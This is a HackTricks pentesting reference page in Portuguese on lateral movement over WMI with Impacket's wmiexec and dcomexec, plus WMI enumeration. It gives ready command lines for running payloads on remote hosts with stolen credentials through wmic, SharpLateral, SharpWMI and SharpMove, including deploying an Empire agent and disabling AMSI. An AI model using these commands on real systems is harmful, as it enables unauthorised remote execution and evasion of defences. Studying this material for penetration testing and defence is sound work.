# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>Como funciona

É possível iniciar processos em hosts nos quais o nome de usuário e a senha ou o hash são conhecidos usando WMI. O Wmiexec executa comandos por meio do WMI, oferecendo uma experiência de shell semi-interativo.

**dcomexec.py:** Usando diferentes endpoints DCOM, este script oferece um shell semi-interativo semelhante ao `wmiexec.py`. O valor selecionado em `-object` determina o endpoint; os objetos compatíveis incluem `MMC20.Application`, `ShellWindows` e `ShellBrowserWindow`, sendo que o último oferece a técnica Shell Browser Window destacada no passo a passo original.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>Recuperação da saída do WMI pelo Impacket

`wmiexec.py` chama `Win32_Process.Create` por DCOM/WMI usando a conta de administrador fornecida. Por padrão, redireciona stdout e stderr para um arquivo temporário cujo nome começa com `__`, seguido de um carimbo de data e hora, no compartilhamento `ADMIN$` do alvo; em seguida, lê o arquivo por SMB e o exclui. Portanto, a recuperação da saída exige acesso DCOM, além de um compartilhamento no qual o processo remoto possa gravar e que possa ser lido por SMB. A opção `-share` seleciona outro compartilhamento para a saída; `-nooutput` executa sem criar uma conexão SMB nem recuperar a saída.<sup>[[4]](#references)</sup>

Um arquivo `__` observado em `ADMIN$` pode, portanto, ser um artefato transitório do resultado de um comando, e não um executável preparado para uso.<sup>[[4]](#references)[[5]](#references)</sup> O caso relatado usou, separadamente, [valores do Registro do Windows para preparar e retornar](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return) comandos executados por DCOM/CIM; esse não é o caminho padrão de saída via SMB do `wmiexec.py`.<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>Fundamentos do WMI

### Namespace

Organizado em uma hierarquia semelhante à de diretórios, o contêiner de nível superior do WMI é \root, sob o qual são organizados diretórios adicionais, chamados de namespaces.<sup>[[1]](#references)</sup>
Comandos para listar namespaces:

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

As classes dentro de um namespace podem ser listadas usando:

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### **Classes**

Conhecer o nome de uma classe WMI, como win32_process, e o namespace em que ela reside é essencial para qualquer operação com WMI.
Comandos para listar as classes cujos nomes começam com `win32`:

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

Invocação de uma classe:

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>Métodos

Os métodos, que são uma ou mais funções executáveis das classes WMI, podem ser executados.

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>Enumeração do WMI

### <span class="translation-source-anchor" id="wmi-service-status"></span>Status do serviço WMI

Comandos para verificar se o serviço WMI está em funcionamento:

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>Informações do sistema e dos processos

Coleta de informações do sistema e dos processos por meio do WMI:

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

Para os atacantes, o WMI é uma ferramenta poderosa para enumerar dados confidenciais sobre sistemas ou domínios.<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

É possível consultar o WMI remotamente para obter informações específicas, como administradores locais ou usuários conectados, com a construção cuidadosa dos comandos.

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**Consultas remotas manuais ao WMI**

É possível identificar discretamente administradores locais e usuários conectados em uma máquina remota por meio de consultas WMI específicas. `wmic` também permite ler um arquivo de texto para executar comandos em vários nós simultaneamente.<sup>[[1]](#references)</sup>

Para executar remotamente um processo via WMI, como a implantação de um agente Empire, utiliza-se a seguinte estrutura de comando. Um valor de retorno igual a "0" indica que a execução foi bem-sucedida:<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

Este processo ilustra a capacidade do WMI de realizar execução remota e enumeração de sistemas, destacando sua utilidade tanto para a administração de sistemas quanto para testes de intrusão.

## <span class="translation-source-anchor" id="automatic-tools"></span>Ferramentas automatizadas

- [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- Você também pode usar **o `wmiexec` do Impacket**.


## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Usando credenciais para assumir o controle de máquinas Windows - Parte 3 (WMI e WinRM)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket – dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Guia para iniciantes do Impacket Tool Kit, Parte 1 – Hacking Articles (Internet Archive)](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket – wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender – 3AM atinge escolas europeias](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
